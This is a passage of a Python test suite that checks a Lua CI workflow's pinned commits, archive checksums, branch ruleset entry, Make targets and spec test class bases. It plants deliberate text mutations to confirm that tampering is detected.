        raise ValueError(f"jobs.lua.steps exceeds {MAX_DIFF_NODES} entries")
    normalised = [_normalise_step(step) for step in steps]  # bound: MAX_DIFF_NODES steps
    return {**data, "jobs": {**jobs, "lua": {**lua, "steps": normalised}}}


def _dict_children(
    path: str, left: dict[object, object], right: dict[object, object],
) -> list[tuple[str, object, object]]:
    """Pair mapping entries by ``_typed_key`` (``right`` then extra ``left``), raising ValueError past MAX_DIFF_NODES."""
    if len(left) > MAX_DIFF_NODES or len(right) > MAX_DIFF_NODES:
        raise ValueError(f"mapping at {path or ROOT_PATH} exceeds {MAX_DIFF_NODES} entries")
    left_entries = {_typed_key(key): value for key, value in left.items()}  # bound: MAX_DIFF_NODES entries
    right_keys = {_typed_key(key) for key in right}  # bound: MAX_DIFF_NODES entries
    children = [
        (_child_path(path, key), left_entries.get(_typed_key(key), _MISSING), right_value)
        for key, right_value in right.items()  # bound: MAX_DIFF_NODES entries
    ]
    for key, left_value in left.items():  # bound: MAX_DIFF_NODES entries
        if _typed_key(key) not in right_keys:
            children.append((_child_path(path, key), left_value, _MISSING))
    return children


def _list_children(path: str, left: list[object], right: list[object]) -> list[tuple[str, object, object]]:
    """Pair list items by index within ``MAX_DIFF_NODES``, padding the shorter list with ``_MISSING``."""
    limit = max(len(left), len(right))
    if limit > MAX_DIFF_NODES:
        raise ValueError(f"sequence at {path or ROOT_PATH} exceeds {MAX_DIFF_NODES} entries")
    return [
        (
            f"{path}[{index}]",
            left[index] if index < len(left) else _MISSING,
            right[index] if index < len(right) else _MISSING,
        )
        for index in range(limit)  # bound: MAX_DIFF_NODES entries
    ]


def workflow_differences(actual: object, expected: object) -> list[str]:
    """Return the paths where ``actual`` and ``expected`` differ after normalising the two pinned commits.

    Normalises ``jobs.lua.steps[*].uses`` matching ``actions/checkout@<40 lowercase hex>`` and
    ``jobs.lua.steps[*].with.ref`` matching ``<40 lowercase hex>`` when ``with.repository`` is
    ``"LuaJIT/LuaJIT"`` on both inputs. Walks up to ``MAX_DIFF_NODES`` queued nodes on an explicit
    stack (raising ``ValueError`` above that bound), treats values of different Python types as
    different, treats two float NaNs as equal, and names missing or extra mapping keys and list items.
    """
    stack: list[tuple[str, object, object]] = [("", _normalise_pins(actual), _normalise_pins(expected))]
    queued = 1
    differences: list[str] = []
    for _ in range(MAX_DIFF_NODES):  # bound: MAX_DIFF_NODES compared nodes
        if not stack:
            return differences
        path, left, right = stack.pop()
        if type(left) is not type(right):
            differences.append(path or ROOT_PATH)
            continue
        if type(left) is dict or type(left) is list:
            children = _dict_children(path, left, right) if type(left) is dict else _list_children(path, left, right)
            queued += len(children)
            if queued > MAX_DIFF_NODES:
                raise ValueError(f"workflow comparison exceeds {MAX_DIFF_NODES} nodes")
            stack.extend(reversed(children))
        elif not (type(left) is float and math.isnan(left) and math.isnan(right)) and left != right:
            differences.append(path or ROOT_PATH)
    return differences


def checksum_faults(data: dict) -> list[str]:
    """Return archive names from ACTIONLINT_ARCHIVE and LUA_SHA256 missing from their lua job steps in ``data``."""
    job = lua_job(data)
    faults: list[str] = []
    actionlint_env = named_step(job, ACTIONLINT_STEP).get("env")
    if not isinstance(actionlint_env, dict) or actionlint_env.get("ARCHIVE_SHA256") != ACTIONLINT_SHA256:
        faults.append(ACTIONLINT_ARCHIVE)
    build_run = named_step(job, BUILD_STEP).get("run")
    lines = build_run.splitlines() if isinstance(build_run, str) else []
    for archive, digest in LUA_SHA256.items():  # bound: two Lua tarballs
        if f"{digest}  {archive}" not in lines:
            faults.append(archive)
    return faults


def _spec_bases(node: ast.ClassDef) -> list[str]:
    """Return ``node`` base spellings naming Lua54SpecCase or LuaSpecCase, raising ValueError past MAX_AST_STATEMENTS."""
    if len(node.bases) > MAX_AST_STATEMENTS:
        raise ValueError(f"class {node.name!r} exceeds {MAX_AST_STATEMENTS} bases")
    bases: list[str] = []
    for base in node.bases:  # bound: MAX_AST_STATEMENTS bases
        if isinstance(base, ast.Attribute) and base.attr in SPEC_BASE_NAMES:
            if isinstance(base.value, ast.Name) and base.value.id == "lua_spec":
                bases.append(f"lua_spec.{base.attr}")
            else:
                bases.append(ast.unparse(base))
        elif isinstance(base, ast.Name) and base.id in SPEC_BASE_NAMES:
            bases.append(base.id)
    return bases


def _record_spec_class(
    name: str, bases: list[str], expected: dict[str, str], seen: dict[str, str], faults: list[str],
) -> None:
    """Update ``seen`` for ``name`` and append a fault when duplicated, non-canonical, unlisted or on the wrong base."""
    shown = name if name.isprintable() else repr(name)
    if name in seen:
        faults.append(f"{shown}: defined more than once")
        return
    if len(bases) != 1 or bases[0] not in CANONICAL_SPEC_BASES:
        seen[name] = ",".join(bases)
        faults.append(f"{shown}: unsupported spec base {', '.join(bases)}")
        return
    actual_base = bases[0]
    seen[name] = actual_base
    if name not in expected:
        faults.append(f"{shown}: unlisted spec class ({actual_base})")
    elif expected[name] != actual_base:
        faults.append(f"{shown}: derives from {actual_base}, expected {expected[name]}")


def spec_class_faults(directory: Path = TESTS) -> list[str]:
    """Check with ``ast`` that top-level spec classes in ``test_lua_*.py`` match the Lua 5.4 and Lua 5.1 lists.

    Reads at most ``MAX_SPEC_FILES`` files and ``MAX_AST_STATEMENTS`` top-level statements per file without
    importing any module, and reports unlisted, wrong-list, duplicate, non-canonical-base and missing classes.
    """
    files = sorted(directory.glob("test_lua_*.py"))
    if len(files) > MAX_SPEC_FILES:
        raise ValueError(f"{directory} holds more than {MAX_SPEC_FILES} test_lua_*.py files")
    expected = {
        **{name: "lua_spec.Lua54SpecCase" for name in LUA54_SPEC_CLASSES},  # bound: LUA54_SPEC_CLASSES
        **{name: "lua_spec.LuaSpecCase" for name in LUA51_SPEC_CLASSES},  # bound: LUA51_SPEC_CLASSES
    }
    seen: dict[str, str] = {}
    faults: list[str] = []
    for path in files:  # bound: MAX_SPEC_FILES files
        tree = ast.parse(path.read_text(encoding="utf-8"), filename=str(path))
        if len(tree.body) > MAX_AST_STATEMENTS:
            raise ValueError(f"{path.name} exceeds {MAX_AST_STATEMENTS} top-level statements")
        for node in tree.body:  # bound: MAX_AST_STATEMENTS statements
            if isinstance(node, ast.ClassDef):
                bases = _spec_bases(node)
                if bases:
                    _record_spec_class(node.name, bases, expected, seen, faults)
    for name, base in expected.items():  # bound: listed spec classes
        if name not in seen:
            faults.append(f"{name}: listed for {base} but missing")
    return faults


def ruleset_checks() -> list[dict]:
    """Return every required_status_checks entry from .github/rulesets/main.json, read with load_unique_json."""
    loaded = load_unique_json(RULESET.read_text(encoding="utf-8"))
    assert isinstance(loaded, dict)
    rules = loaded["rules"]
    assert isinstance(rules, list)
    return [
        check
        for rule in rules  # bound: rules in the ruleset file
        if rule["type"] == "required_status_checks"
        for check in rule["parameters"]["required_status_checks"]  # bound: checks in one rule
    ]


class CiRuleTests(unittest.TestCase):
    """Check the main ruleset entry, Make dry-runs, lua.yml pins, pip locks, JSON copy, digests and spec class bases.

    Without PyYAML the shared loader fails the YAML workflow checks instead of skipping them.
    """

    def test_ruleset_requires_lua_job(self) -> None:
        """The main ruleset requires the lua job name once, reported by the GitHub Actions app."""
        job_name = lua_job()["name"]
        entries = [check for check in ruleset_checks() if check["context"] == job_name]  # bound: ruleset checks
        self.assertEqual(len(entries), 1, entries)
        self.assertEqual(entries[0].get("integration_id"), GITHUB_ACTIONS_APP)

    @unittest.skipIf(shutil.which("make") is None, "make is not installed")
    def test_make_targets_pass_required(self) -> None:
        """make -n test and make -n verify-all pass BULLSHIFT_LUA_REQUIRED="1" when unset; make -n test forwards "0"."""
        base = {key: value for key, value in os.environ.items()  # bound: inherited environment variables
                if key not in ("BULLSHIFT_LUA_REQUIRED", "MAKEFLAGS", "MAKELEVEL")}
        cases = (("test", "1", base), ("verify-all", "1", base), ("test", "0", dict(base, BULLSHIFT_LUA_REQUIRED="0")))
        for target, value, env in cases:  # bound: three cases
            with self.subTest(target=target, value=value):
                result = subprocess.run(["make", "-n", target], cwd=ROOT, env=env, capture_output=True,
                                        text=True, timeout=60, check=False)
                self.assertEqual(result.returncode, 0, result.stderr)
                self.assertIn(f'BULLSHIFT_LUA_REQUIRED="{value}" python3 -I -m', result.stdout)

    def test_workflow_equals_reviewed_copy(self) -> None:
        """Parsed .github/workflows/lua.yml has no differences against tests/fixtures/lua_workflow.json."""
        self.assertEqual(workflow_differences(workflow(), reviewed_workflow()), [])

    def test_workflow_pip_locks_resolve_in_checkout(self) -> None:
        """Trivy resolves both pip locks to tracked paths and rejects both under a planted bullshift directory."""
        scan = tool_loader.load_tool("tools/trivy_scan/scan.py")
        consumer = WORKFLOW.relative_to(ROOT).as_posix()
        locks = {"requirements-test.txt", ".config/reuse/requirements.txt"}
        tracked = {consumer, *locks}
        entries = scan.tree.tracked_entries(ROOT)
        self.assertLessEqual(tracked, {path for _, stage, path in entries if stage == 0})  # bound: index entries
        self.assertTrue(scan.consumer_locks_ok(ROOT, tracked, locks))

        text = WORKFLOW.read_text(encoding="utf-8")
        install = "      - name: Install test dependencies\n"
        planted = text.replace(_FETCH_DEPTH, _FETCH_DEPTH + "          path: bullshift\n", 1)
        planted = planted.replace(install, install + "        working-directory: bullshift\n", 1)
        self.assertEqual(
            workflow_differences(load_unique_yaml(planted), workflow()),
            ["jobs.lua.steps[1].with.path", "jobs.lua.steps[2].working-directory"],
        )
        with tempfile.TemporaryDirectory() as folder:
            root = Path(folder)
            (root / consumer).parent.mkdir(parents=True)
            (root / consumer).write_text(planted, encoding="utf-8")
            with contextlib.redirect_stdout(io.StringIO()) as output:
                self.assertFalse(scan.consumer_locks_ok(root, tracked, locks))
            for lock in locks:  # bound: two pip locks
                self.assertIn(f"pip lock 'bullshift/{lock}' must be tracked and reported as a pip target", output.getvalue())

    def test_active_pins_reads_moved_pins_and_refuses_faults(self) -> None:
        """active_pins reads live and moved workflow pins, refuses each planted pin fault, and bounds line count."""
        text = WORKFLOW.read_text(encoding="utf-8")
        checkout_commit, checkout_version, luajit_commit = active_pins(text)
        self.assertRegex(checkout_commit, r"\A[0-9a-f]{40}\Z")
        self.assertRegex(checkout_version, r"\Av[0-9][0-9A-Za-z._+-]*\Z")
        self.assertRegex(luajit_commit, r"\A[0-9a-f]{40}\Z")
        prefix = "actions/checkout@"
        old_checkout = f"{prefix}{checkout_commit}  # {checkout_version}"
        checkout_line = f"        uses: {old_checkout}\n"
        old_luajit = f"          ref: {luajit_commit}\n"
        self.assertEqual(text.count(checkout_line), 2)
        self.assertEqual(text.count(old_luajit), 1)
        moved_checkout = ("b" if checkout_commit == "a" * 40 else "a") * 40
        moved_version = "v9.9.9" if checkout_version != "v9.9.9" else "v9.9.8"
        moved_luajit = ("e" if luajit_commit == "f" * 40 else "f") * 40
        moved_text = text.replace(
            old_checkout, f"{prefix}{moved_checkout}  # {moved_version}",
        ).replace(old_luajit, f"          ref: {moved_luajit}\n", 1)
        self.assertNotEqual(moved_text, text)
        self.assertEqual(active_pins(moved_text), (moved_checkout, moved_version, moved_luajit))
        faults = _text_pin_faults(text, checkout_commit, checkout_version, luajit_commit)
        for label, planted, pattern in faults:  # bound: thirteen planted pin faults
            with self.subTest(fault=label):
                self.assertNotEqual(planted, text)
                with self.assertRaisesRegex(AssertionError, pattern):
                    active_pins(planted)
        with mock.patch(f"{__name__}.MAX_DIFF_NODES", 2), self.assertRaisesRegex(ValueError, "exceeds 2"):
            active_pins("a\nb\nc\n")

    def test_active_pins_verifies_parsed_steps_and_rejects_run_block_decoys(self) -> None:
        """Return None after checking parsed jobs.lua.steps and run-block decoys; raises AssertionError on mismatch."""
        text = WORKFLOW.read_text(encoding="utf-8")
        checkout_commit, checkout_version, luajit_commit = active_pins(text)
        old_checkout = f"actions/checkout@{checkout_commit}  # {checkout_version}"
        checkout_line = f"        uses: {old_checkout}\n"
        run_checkout = f"          uses: {old_checkout}\n"
        quoted_bad = f"        uses: 'actions/checkout@{'0' * 40}'\n"
        old_luajit = f"          ref: {luajit_commit}\n"
        anchor = "          lua5.1 -v\n"
        decoy_job = "\n  decoy:\n    steps:\n      - name: Decoy\n" + checkout_line
        faults = (
            ("third-checkout-in-run", text.replace(anchor, anchor + run_checkout, 1),
             r"expected 2 uses: actions/checkout@ lines, found 3"),
            ("checkouts-in-run-not-steps",
             text.replace(checkout_line, "        run: 'true'\n").replace(anchor, anchor + run_checkout * 2, 1),
             r"expected 2 parsed actions/checkout@ steps in jobs\.lua\.steps, found 0"),
            ("second-checkout-in-other-job", text.replace(checkout_line, "        run: 'true'\n", 1) + decoy_job,
             r"expected 2 parsed actions/checkout@ steps in jobs\.lua\.steps, found 1"),
            ("quoted-mismatched-checkout", text.replace(checkout_line, quoted_bad, 1) + decoy_job,
             r"parsed checkout step uses"),
            ("luajit-ref-in-run-not-with", text.replace(old_luajit, "", 1).replace(anchor, anchor + old_luajit, 1),
             r"parsed LuaJIT/LuaJIT with\.ref"),
            ("wrong-luajit-repository",
             text.replace("          repository: LuaJIT/LuaJIT\n", "          repository: other/LuaJIT\n", 1),
             r"expected 1 parsed LuaJIT/LuaJIT checkout step, found 0"),
            ("two-luajit-repositories",
             text.replace(_FETCH_DEPTH, _FETCH_DEPTH + "          repository: LuaJIT/LuaJIT\n", 1),
             r"expected 1 parsed LuaJIT/LuaJIT checkout step, found 2"),
            ("missing-lua-job-steps", text.replace("  lua:\n", "  other:\n", 1),
             r"jobs\.lua\.steps is missing or not a sequence"),
        )
        for label, planted, pattern in faults:  # bound: eight planted parsed-step pin faults
            with self.subTest(fault=label):
                self.assertNotEqual(planted, text)
                with self.assertRaisesRegex(AssertionError, pattern):
                    active_pins(planted)

    def test_import_succeeds_when_workflow_has_bad_pin(self) -> None:
        """Return None after child-process import exit 0 on a tag-pinned copy; raises AssertionError on fail."""
        with tempfile.TemporaryDirectory() as folder:
            temp_root = Path(folder)
            shutil.copytree(
                TESTS, temp_root / "tests", ignore=shutil.ignore_patterns("__pycache__", "*.pyc"),
            )
            shutil.copytree(ROOT / ".github", temp_root / ".github")
            copied_workflow = temp_root / ".github" / "workflows" / "lua.yml"
            text = copied_workflow.read_text(encoding="utf-8")
            checkout_commit, checkout_version, _ = active_pins(text)
            bad_text = text.replace(
                f"actions/checkout@{checkout_commit}", f"actions/checkout@{checkout_version}", 1,
            )
            self.assertNotEqual(bad_text, text)
            copied_workflow.write_text(bad_text, encoding="utf-8")
            with self.assertRaises(AssertionError):
                active_pins(bad_text)
            script = (
                "import pathlib, sys\n"
                "sys.path.insert(0, str(pathlib.Path.cwd() / 'tests'))\n"
                "import test_lua_runtimes\n"
                "expected = (pathlib.Path.cwd() / '.github' / 'workflows' / 'lua.yml').resolve()\n"
                "assert test_lua_runtimes.WORKFLOW.resolve() == expected\n"
                "try:\n"
                "    test_lua_runtimes.active_pins(test_lua_runtimes.WORKFLOW.read_text(encoding='utf-8'))\n"
                "except AssertionError:\n"
                "    pass\n"
                "else:\n"
                "    raise SystemExit('expected AssertionError from active_pins')\n"
            )
            result = subprocess.run(
                [sys.executable, "-I", "-B", "-c", script],
                cwd=temp_root,
                capture_output=True,
                text=True,
                timeout=lua_spec.RUN_SECONDS,
                check=False,
            )
            self.assertEqual(result.returncode, 0, result.stdout + result.stderr)

    def test_moved_40_hex_commits_match_reviewed_copy(self) -> None:
        """Replacing the checkout and LuaJIT pins with other 40-lowercase-hex commits produces no difference."""
        text = WORKFLOW.read_text(encoding="utf-8")
        checkout_commit, _, luajit_commit = active_pins(text)
        self.assertEqual(text.count(checkout_commit), 2)
        self.assertEqual(text.count(luajit_commit), 1)
        moved_checkout = ("b" if checkout_commit == "a" * 40 else "a") * 40
        moved_luajit = ("e" if luajit_commit == "f" * 40 else "f") * 40
        moved = text.replace(checkout_commit, moved_checkout).replace(luajit_commit, moved_luajit)
        self.assertNotEqual(moved, text)
        self.assertEqual(workflow_differences(load_unique_yaml(moved), reviewed_workflow()), [])

    def test_planted_workflow_edits_are_found(self) -> None:
        """Each planted edit, missing step and swapped step pair in lua.yml reports its exact differing paths."""
        text = WORKFLOW.read_text(encoding="utf-8")
        pins = active_pins(text)
        reviewed = reviewed_workflow()
        planted_edits = (*STATIC_WORKFLOW_EDITS, *pinned_workflow_edits(*pins))
        for old, new, expected in planted_edits:  # bound: cases in STATIC_WORKFLOW_EDITS + pinned_workflow_edits
            with self.subTest(expected=expected, new=new):
                self.assertEqual(text.count(old), 1, old)
                parsed = load_unique_yaml(text.replace(old, new, 1))
                self.assertEqual(workflow_differences(parsed, reviewed), expected)
        run_tests = "\n      - name: Run tests\n"
        self.assertEqual(text.count(run_tests), 1)
        without_last = text[:text.index(run_tests)] + "\n"
        self.assertEqual(workflow_differences(load_unique_yaml(without_last), reviewed), ["jobs.lua.steps[7]"])
        swapped = workflow()
        steps = swapped["jobs"]["lua"]["steps"]
        steps[5], steps[6] = steps[6], steps[5]
        self.assertEqual(
            workflow_differences(swapped, reviewed),
            [
                "jobs.lua.steps[5].name",
                "jobs.lua.steps[5].shell",
                "jobs.lua.steps[5].working-directory",
                "jobs.lua.steps[5].run",
                "jobs.lua.steps[6].name",
                "jobs.lua.steps[6].run",
                "jobs.lua.steps[6].shell",
                "jobs.lua.steps[6].working-directory",
            ],
        )

    def test_workflow_differences_types_keys_and_bounds(self) -> None:
        """Different types, special keys, NaNs, missing steps, duplicate JSON keys and oversized objects are checked."""
        self.assertEqual(workflow_differences(0, False), [ROOT_PATH])
        self.assertEqual(workflow_differences(1, "1"), [ROOT_PATH])
        self.assertEqual(workflow_differences({False: 1}, {0: 1}), ["[0]", "[False]"])
        self.assertEqual(workflow_differences({1: 0}, {"1": 0}), ["['1']", "[1]"])
        self.assertEqual(workflow_differences({"a.b": 1}, {"a.b": 2}), ["['a.b']"])
        self.assertEqual(workflow_differences({float("nan"): 1}, {float("nan"): 1}), [])
        self.assertEqual(workflow_differences(float("nan"), float("nan")), [])
        with self.assertRaises(AssertionError):
            named_step({"steps": []}, "Run tests")
        with self.assertRaisesRegex(ValueError, "duplicate JSON key 'a'"):
            load_unique_json('{"a": 1, "a": 2}')
        with mock.patch(f"{__name__}.MAX_JSON_PAIRS", 1), self.assertRaisesRegex(ValueError, "exceeds 1"):
            load_unique_json('{"a": 1, "b": 2}')
        with mock.patch(f"{__name__}.MAX_DIFF_NODES", 2):
            for call in (  # bound: four MAX_DIFF_NODES overflow paths
                lambda: _normalise_pins({"jobs": {"lua": {"steps": [1, 2, 3]}}}),
                lambda: _dict_children("", {"a": 1, "b": 2, "c": 3}, {}),
                lambda: _list_children("", [1, 2, 3], []),
                lambda: workflow_differences([1, 2], [1, 2]),
            ):
                with self.assertRaisesRegex(ValueError, "exceeds 2"):
                    call()

    def test_workflow_checksums_match_constants(self) -> None:
        """lua.yml carries LUA_SHA256 and ACTIONLINT_SHA256 in its steps, and planted digest edits fail."""
        self.assertEqual(checksum_faults(workflow()), [])
        text = WORKFLOW.read_text(encoding="utf-8")
        planted = (
            (LUA_SHA256["lua-5.1.5.tar.gz"], "0" * 64, ["lua-5.1.5.tar.gz"]),
            (LUA_SHA256["lua-5.4.9.tar.gz"], "0" * 64, ["lua-5.4.9.tar.gz"]),
            (ACTIONLINT_SHA256, "0" * 64, [ACTIONLINT_ARCHIVE]),
        )
        for old, new, expected in planted:  # bound: three pinned archive digests
            with self.subTest(expected=expected):
                self.assertEqual(text.count(old), 1, old)
                mutated = load_unique_yaml(text.replace(old, new, 1))
                assert isinstance(mutated, dict)
                self.assertEqual(checksum_faults(mutated), expected)

    def test_spec_classes_match_reviewed_lists(self) -> None:
        """AST scan of tests/test_lua_*.py matches the Lua 5.4 and Lua 5.1 lists and names each planted fault."""
        self.assertEqual(spec_class_faults(), [])
        sources = {path.name: path.read_text(encoding="utf-8")
                   for path in sorted(TESTS.glob("test_lua_*.py"))}  # bound: test_lua_*.py files
        with tempfile.TemporaryDirectory() as folder:
            root = Path(folder)
            for name, content in sources.items():  # bound: test_lua_*.py files
                (root / name).write_text(content, encoding="utf-8")
            extra = root / "test_lua_extra.py"
            for snippet, expected in (  # bound: four extra-file planted cases
                ("class Extra54(lua_spec.Lua54SpecCase):\n    pass\n",
                 "Extra54: unlisted spec class (lua_spec.Lua54SpecCase)"),
                ("class Extra51(lua_spec.LuaSpecCase):\n    pass\n",
                 "Extra51: unlisted spec class (lua_spec.LuaSpecCase)"),
                ("class ClocksSpecTest(lua_spec.Lua54SpecCase):\n    pass\n",
                 "ClocksSpecTest: defined more than once"),
                ("class BareSpec(Lua54SpecCase):\n    pass\n",
                 "BareSpec: unsupported spec base Lua54SpecCase"),
            ):
                extra.write_text('raise RuntimeError("must not import")\n' + snippet, encoding="utf-8")
                self.assertEqual(spec_class_faults(root), [expected])
            extra.unlink()
            for filename, old_base, new_base, class_name in (  # bound: two wrong-list cases
                ("test_lua_clocks.py", "Lua54SpecCase", "LuaSpecCase", "ClocksSpecTest"),
                ("test_lua_board_save.py", "LuaSpecCase", "Lua54SpecCase", "BoardSaveSpecTest"),
            ):
                (root / filename).write_text(sources[filename].replace(old_base, new_base), encoding="utf-8")
                self.assertEqual(
                    spec_class_faults(root),
                    [f"{class_name}: derives from lua_spec.{new_base}, expected lua_spec.{old_base}"],
                )
                (root / filename).write_text(sources[filename], encoding="utf-8")
            for filename, expected in (  # bound: two missing-class cases
                ("test_lua_units.py", "UnitsSpecTest: listed for lua_spec.Lua54SpecCase but missing"),
                ("test_lua_board_save.py", "BoardSaveSpecTest: listed for lua_spec.LuaSpecCase but missing"),
            ):
                (root / filename).unlink()
                self.assertEqual(spec_class_faults(root), [expected])
                (root / filename).write_text(sources[filename], encoding="utf-8")
        with mock.patch(f"{__name__}.MAX_SPEC_FILES", 1), self.assertRaisesRegex(ValueError, "more than 1"):
            spec_class_faults()
        with mock.patch(f"{__name__}.MAX_AST_STATEMENTS", 1):
            with self.assertRaisesRegex(ValueError, "exceeds 1 top-level"):
                spec_class_faults()
            two_bases = ast.parse("class Two(A, B):\n    pass\n").body[0]
            assert isinstance(two_bases, ast.ClassDef)
            with self.assertRaisesRegex(ValueError, "exceeds 1 bases"):
                _spec_bases(two_bases)


class WrapperLuaRequiredTests(unittest.TestCase):
    """The wrapper behaviour tests of tests/test_ge_mcp_editor.py fail without Lua 5.1 only for BULLSHIFT_LUA_REQUIRED=1."""

    def test_wrapper_without_lua_follows_required(self) -> None:
        """With no lua5.1 or luajit, a wrapper test fails naming the variable when it is 1 and skips otherwise."""
        try:
            import test_ge_mcp_editor as editor_tests
        except ModuleNotFoundError:  # pragma: no cover
            from tests import test_ge_mcp_editor as editor_tests  # type: ignore[no-redef]
        for value in ("1", None, "0"):  # bound: three values
            with self.subTest(value=value):
                environment = {} if value is None else {"BULLSHIFT_LUA_REQUIRED": value}
                result = unittest.TestResult()
                case = editor_tests.WrapperLua("test_waits_for_hooks_then_arms_on_each_open")
                with (
                    mock.patch.object(lua_spec, "os", environ=environment),
                    mock.patch.object(editor_tests, "lua_interpreters", return_value=[]),
                ):
                    case.run(result)
                self.assertEqual(result.errors, [])
                if value == "1":
                    self.assertEqual(len(result.failures), 1)
                    self.assertIn("BULLSHIFT_LUA_REQUIRED=1", result.failures[0][1])
                    self.assertEqual(result.skipped, [])
                else:
                    self.assertEqual(result.failures, [])
                    self.assertEqual(len(result.skipped), 1)


if __name__ == "__main__":
    unittest.main()
